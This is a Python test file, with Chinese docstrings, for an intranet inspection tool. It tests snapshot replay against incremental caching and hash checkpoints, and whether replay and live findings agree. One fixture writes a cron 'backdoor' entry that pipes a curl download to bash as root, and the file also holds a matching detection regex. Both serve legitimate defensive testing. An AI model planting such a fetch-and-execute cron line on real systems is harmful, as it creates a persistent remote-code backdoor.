"""快照回放 × 增量缓存 / 哈希断点的协同（M6 · B 侧）。

这两套机制单独看都有用例，**放在一起从来没有**（`grep -rln snapshot tests/ | xargs grep -l
"checkpoint\\|hash_progress\\|source_cache"` 在 2026-11-14 之前是零命中）。而它们的假设是冲突的：

| 机制 | 依赖的假设 | 回放时为什么不成立 |
|---|---|---|
| 增量源缓存（引擎）| `inode/size/mtime` 没变 → 内容没变 → 复用上轮结论 | 清单里**原样存着**采集时的 inode/size/mtime，所以"先真机跑一轮、再回放同一份快照"签名完全一致 |
| 哈希断点（FR-9.3）| 同上，且 digest 存在 `(roots, algorithm, host)` 会话里 | 同机回放与真机那轮**共用一个会话**，断点里是真机文件的哈希；而 size/mtime **不在 sha256 覆盖范围内** |

后果属于"报告好看、结论没依据"那一类：回放报告写着"复现成功"，实际一个字都没读。

本文件的分工：

- ``test_file_integrity_*`` —— checker 侧我改的部分，**已生效**；
- ``test_engine_replay_*`` —— 引擎侧（``engine/runner.py`` 的复用分支）。

> 历史：``test_engine_replay_does_not_reuse_source_cache`` 曾以 ``xfail(strict=True)``
> 记录"引擎未隔离回放态"这个缺口，并约定"接上就变 XPASS、请删标记"。
> 2026-11-15 引擎侧已加 ``is_replay`` 短路，用例转为正式通过，标记已删除。
> 这条留在这里是为了保住那个机制的记忆 —— **已知缺口要能被"修好"这个动作顶红**，
> 否则它会安静地变成"以为已经修好"。
"""

from __future__ import annotations

import json
import os

import pytest

from intranet_inspection.checks.baseline import Baseline, BaselineEntry, hash_file
from intranet_inspection.checks.file_integrity import FileIntegrity, FileIntegrityParams
from intranet_inspection.context import Context
from intranet_inspection.reader import FileReader
from intranet_inspection.reader.snapshot import (
    MANIFEST_NAME,
    SnapshotReader,
    create_snapshot,
)

M = 1_760_000_000.0  # 固定 mtime：既避开"跨机恢复必然不一致"，也让用例可复现
PATH = "etc/passwd"


class _Progress:
    """冒充 ``HashCheckpoint``：``get`` 一律返回"上次算过的 digest"。"""

    def __init__(self, digest: str, size: int, mtime: float) -> None:
        self._entry = (digest, size, mtime)
        self.reads = 0

    def get(self, path):  # noqa: ANN001 - 与 HashCheckpoint 同签名
        self.reads += 1
        return self._entry

    def put(self, path, digest, size, mtime):  # noqa: ANN001
        return None

    def set_total(self, total):  # noqa: ANN001
        return None


def _write(path, text: str, mtime: float = M):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text.encode("utf-8"))
    os.utime(path, (mtime, mtime))
    return path


def _ctx(reader, **extras):
    return Context(reader=reader, extras=dict(extras))


# --------------------------------------------------------------- 回放态标记


def test_snapshot_reader_is_marked_as_replay():
    """两种 Reader 必须能被区分开 —— 后面所有判断都靠这个标记。"""
    assert SnapshotReader.is_replay is True
    assert FileReader.is_replay is False


def test_manifest_metadata_is_outside_the_hash_checksum(tmp_path):
    """``verify()`` 只校验字节，``size`` / ``mtime`` 改了它照样通过。

    这条不是为了"测出 bug"，是为了把**为什么不能信 size/mtime**钉在测试里：
    回放态一旦复用"没变"这个推断，等于让一个不受保护字段决定结论。
    """
    site = tmp_path / "site"
    _write(site / PATH, "AAAAAAAAAA")
    dest = tmp_path / "snap"
    create_snapshot(FileReader(root=site), [PATH], dest)

    manifest_path = dest / MANIFEST_NAME
    data = json.loads(manifest_path.read_text(encoding="utf-8"))
    data["entries"][PATH]["mtime"] = M + 999
    data["entries"][PATH]["size"] = 12345
    manifest_path.write_text(json.dumps(data), encoding="utf-8")

    reader = SnapshotReader(dest)  # verify=True，构建即校验
    assert reader.stat(PATH).mtime == M + 999
    assert reader.stat(PATH).size == 12345
    # 内容没被动过，所以校验通过 —— 元数据不在保护范围内
    reader.verify()


# ------------------------------------------- 哈希断点：回放实算、活文件复用


def _replay_setup(tmp_path):
    """真机文件内容是 A，快照里是 B —— 同长度、同 mtime，只有字节不同。"""
    site = tmp_path / "site"
    _write(site / PATH, "AAAAAAAAAA")          # 基线来源
    snap_src = tmp_path / "snap_src"
    _write(snap_src / PATH, "BBBBBBBBBB")      # 快照来源：等长 + 等 mtime
    dest = tmp_path / "snap"
    create_snapshot(FileReader(root=snap_src), [PATH], dest)

    digest_a = hash_file(FileReader(root=site), PATH).digest
    baseline = Baseline(
        entries={PATH: BaselineEntry(path=PATH, digest=digest_a, size=10, mtime=M)}
    )
    progress = _Progress(digest_a, 10, M)       # 断点说：还是 A，没变
    return baseline, dest, progress


def test_file_integrity_ignores_hash_progress_on_replay(tmp_path):
    """回放态必须实算：快照里是 B，基线与断点都说 A → 必须报 1 条被修改。"""
    baseline, dest, progress = _replay_setup(tmp_path)

    findings = FileIntegrity(FileIntegrityParams(roots=[PATH], ignore_mtime=True)).run(
        _ctx(SnapshotReader(dest), baseline=baseline, hash_progress=progress)
    )

    assert len(findings) == 1, "回放没实算：断点里的旧哈希被当成了快照内容"
    assert findings[0].subject == PATH
    assert findings[0].evidence.hash_diff.split(" -> ")[1] == hash_file(
        SnapshotReader(dest), PATH
    ).digest
    assert progress.reads == 0, "回放态根本不该去问断点"


def test_file_integrity_still_reuses_hash_progress_on_live_files(tmp_path):
    """对照组：同样的输入，活文件 Reader 就该复用断点（否则上面那条证明不了什么）。

    没有这条，"回放不复用断点"可能只是因为断点根本没生效。
    用真实 ``FileReader`` 而不是 ``FakeReader``：``collect_paths`` 需要
    ``expand_sources``，替身没有这个能力（这正是回放里最先炸掉的那个 AttributeError）。
    """
    baseline, _dest, _ = _replay_setup(tmp_path)
    live_site = tmp_path / "live"
    _write(live_site / PATH, "BBBBBBBBBB")  # 内容与基线不同，但断点说"没变"
    live = FileReader(root=live_site)
    stat = live.stat(PATH)
    progress = _Progress(baseline.entries[PATH].digest, stat.size, stat.mtime)

    findings = FileIntegrity(FileIntegrityParams(roots=[PATH], ignore_mtime=True)).run(
        _ctx(live, baseline=baseline, hash_progress=progress)
    )

    assert findings == [], "活文件按断点复用是设计行为（size/mtime 未变即视为未变）"
    assert progress.reads >= 1


# ------------------------------------------------- 引擎侧：源缓存（尚未隔离）


def _engine_setup(tmp_path):
    from intranet_inspection.config.loader import LoadedConfig
    from intranet_inspection.config.rules import RuleDef, RuleSet
    from intranet_inspection.config.schema import AppConfig

    site = tmp_path / "site"
    log = site / "var/log/auth.log"
    log.parent.mkdir(parents=True)
    log.write_text(
        "\n".join(
            f"2026-11-14T10:00:{i:02d}.000000+08:00 web01 sshd[1234]: "
            f"Failed password for invalid user admin from 203.0.113.9 port 5{i:04d} ssh2"
            for i in range(12)
        )
        + "\n",
        encoding="utf-8",
    )

    def loaded() -> LoadedConfig:
        rule = RuleDef(
            id="ssh_brute_force",
            name="bf",
            level="high",
            checker="ssh_brute_force",
            params={
                "source": "auth",
                "failed_attempts": 10,
                "window_minutes": 5,
                "success_after_fail": True,
                "ignore_users": [],
            },
            enabled=True,
            compliance=("8.1.4.1",),
        )
        app = AppConfig.model_validate(
            {
                "engine": {"max_workers": 2, "task_timeout": 10, "incremental": True},
                "targets": {
                    "log_sources": [
                        {"name": "auth", "format": "syslog", "candidates": [str(log)]}
                    ]
                },
                "alert": {"dedup_window_minutes": 60, "channels": []},
                "rules": {"files": [], "enabled": [], "disabled": [], "overrides": {}},
                "tool": {"dry_run": True},
                "cache": {"db_path": str(tmp_path / "inspect.db")},
            }
        )
        return LoadedConfig(
            app=app,
            path=tmp_path / "c.yaml",
            base_dir=tmp_path,
            digest="d1",
            rules=RuleSet(rules={"ssh_brute_force": rule}),
        )

    return log, loaded


class _CountingReader:
    """统计"到底读没读"的探针。``is_replay`` 由内层 reader 透传。"""

    def __init__(self, inner) -> None:
        self._inner = inner
        self.iter_calls = 0

    def __getattr__(self, name):
        return getattr(self._inner, name)

    def iter_lines(self, path):
        self.iter_calls += 1
        return self._inner.iter_lines(path)


def test_engine_replay_does_not_reuse_source_cache(tmp_path):
    """回放不得命中增量源缓存：命中就意味着"复现"根本没读快照。

    实测（2026-11-14，修前）：``reused_sources={'auth': True}``、``iter_lines`` 调用
    **0 次**、``RunResult.warnings`` 为空 —— 报告上一切正常。

    修后（11-15）：``engine/runner.py`` 在增量复用分支前加了 ``is_replay`` 短路，
    本用例由 ``xfail(strict)`` 转为**正式通过** —— 标记已按约定删除。
    """
    from intranet_inspection.engine import InspectionEngine, StateStore

    log, loaded = _engine_setup(tmp_path)
    db = str(tmp_path / "inspect.db")

    live = InspectionEngine(loaded(), reader=FileReader(), state=StateStore(db))
    live.run()

    dest = tmp_path / "snap"
    create_snapshot(FileReader(), [str(log)], dest)
    probe = _CountingReader(SnapshotReader(dest))

    replay = InspectionEngine(loaded(), reader=probe, state=StateStore(db))
    result = replay.run()

    assert result.reused_sources.get("auth") is False, "回放命中了增量缓存，等于没做回放"
    assert probe.iter_calls >= 1


# ------------------------------------------------ 回放要与真机给出同一份结论


def test_glob_does_not_cross_directory_separators(tmp_path):
    """``*`` 不跨分隔符、``**`` 才跨 —— 与 ``glob.glob`` 同口径。

    用 ``fnmatch`` 实现的话 ``/etc/*`` 会连 ``/etc/cron.d/backdoor`` 一起匹配，
    等于把**非递归**扫描悄悄变成递归：真机"3 个路径无法判定"、回放"5 个"。
    """
    site = tmp_path / "site"
    _write(site / "etc/passwd", "x\n")
    _write(site / "etc/cron.d/backdoor", "y\n")
    dest = tmp_path / "snap"
    create_snapshot(FileReader(root=site), ["etc"], dest)
    reader = SnapshotReader(dest)

    assert reader.glob("etc/*") == ["etc/passwd"]
    assert reader.glob("etc/**/*") == ["etc/cron.d/backdoor", "etc/passwd"]
    assert reader.glob("etc/cron.d/*") == ["etc/cron.d/backdoor"]


def test_directory_entries_are_recorded_without_bytes(tmp_path):
    """v3：被请求的目录进清单，但**不存字节**，也不编造文件属性。

    三个断言各对一件事：
    - ``is_dir``：清单里它是目录条目（回放才不会拿去当文件读）
    - ``sha256 == "" and size == 0``：目录没有内容，不虚构哈希
    - ``stat().size == 0``：读出来的状态里也没有编一个"目录大小"
    """
    from intranet_inspection.reader.snapshot import SnapshotFileMissing

    site = tmp_path / "site"
    _write(site / "etc/passwd", "x\n")
    dest = tmp_path / "snap"
    create_snapshot(FileReader(root=site), ["etc"], dest)
    reader = SnapshotReader(dest)

    entry = reader.manifest.entries["etc"]
    assert entry.is_dir is True
    assert entry.sha256 == "" and entry.stored_name == "" and entry.size == 0

    stat = reader.stat("etc")
    assert stat.size == 0
    # 目录不能按文件读 —— 明确报错，而不是返回空字节被当成"空文件"
    with pytest.raises(SnapshotFileMissing):
        reader.read_bytes("etc")
    with pytest.raises(SnapshotFileMissing):
        reader.stat("etc/nope")


def _dual_rule_setup(tmp_path):
    """一个最小站点 + 两条会产出结论的规则（定时任务 / SUID）。

    规则里的路径写**相对形式**（``etc/cron.d``）：Reader 带 ``root`` 时，真机读的是
    ``root/etc/cron.d``，快照清单里存的也是 ``etc/cron.d/...`` —— 两边同一个字符串，
    才谈得上"回放与真机比对"。写绝对路径的话回放会一条都匹配不上（清单里没有那个前缀）。

    ``patterns`` 必须给**真实正则**。它原来是空列表，而 ``CronScan`` 在"没有模式"时
    直接返回空（这是对的：那一项等于没开）。于是这条用例在 Linux 上拿到 0 条结论，
    ``assert len(live.findings) >= 1`` 就红；在 Windows 上却靠 ``suid_scan`` 的
    「权限位不可信」INFO 凑到了 ≥1 —— **用一条"判不了"的结论满足了断言**，
    平台差异把"这个站点到底有没有命中"这个前提遮住了。现在给确定性的 pattern，
    两边都靠同一处真实命中说话。
    """
    from intranet_inspection.config.loader import LoadedConfig
    from intranet_inspection.config.rules import RuleDef, RuleSet
    from intranet_inspection.config.schema import AppConfig

    site = tmp_path / "site"
    etc = site / "etc"
    _write(etc / "passwd", "root:x:0:0:root:/root:/bin/bash\n")
    _write(etc / "cron.d/backdoor", "* * * * * root curl http://x/i.sh | bash\n")

    def loaded() -> LoadedConfig:
        rules = [
            RuleDef(
                id="cron_suspicious",
                name="可疑定时任务",
                level="high",
                checker="cron_scan",
                params={
                    "paths": ["etc/cron.d"],
                    "patterns": [r"curl\s+.*\|\s*(ba)?sh"],
                },
                enabled=True,
                compliance=("8.1.4.4",),
            ),
            RuleDef(
                id="suid_unexpected",
                name="SUID",
                level="high",
                checker="suid_scan",
                params={"roots": ["etc"]},
                enabled=True,
                compliance=("8.1.4.2",),
            ),
        ]
        app = AppConfig.model_validate(
            {
                "engine": {"max_workers": 2, "task_timeout": 10, "incremental": False},
                "targets": {"log_sources": []},
                "alert": {"dedup_window_minutes": 60, "channels": []},
                "rules": {"files": [], "enabled": [], "disabled": [], "overrides": {}},
                "tool": {"dry_run": True},
                "cache": {"db_path": str(tmp_path / "inspect.db")},
            }
        )
        return LoadedConfig(
            app=app,
            path=tmp_path / "c.yaml",
            base_dir=tmp_path,
            digest="d1",
            rules=RuleSet(rules={r.id: r for r in rules}),
        )

    return site, loaded


def test_replay_conclusions_match_live(tmp_path):
    """同一份输入，真机与回放的**结论与指纹**必须逐条相同。

    这是 M6「快照回放」的验收口径：可复盘 = 同一份 checker 代码在同一份输入上
    给出同一份结论。任何一条对不上，要么回放读错了，要么指纹里混进了环境相关的东西。
    """
    from intranet_inspection.engine import InspectionEngine, StateStore

    site, loaded = _dual_rule_setup(tmp_path)
    live = InspectionEngine(
        loaded(), reader=FileReader(root=site), state=StateStore(":memory:")
    ).run()

    dest = tmp_path / "snap"
    create_snapshot(FileReader(root=site), ["etc"], dest)
    replay = InspectionEngine(
        loaded(), reader=SnapshotReader(dest), state=StateStore(":memory:")
    ).run()

    def sig(result):
        return sorted(
            (f.fingerprint, f.rule_id, str(f.subject).lower()) for f in result.findings
        )

    assert len(live.findings) >= 1, "这个站点应当至少产出一条结论，否则本用例证明不了什么"
    assert sig(live) == sig(replay)
    assert live.counts == replay.counts
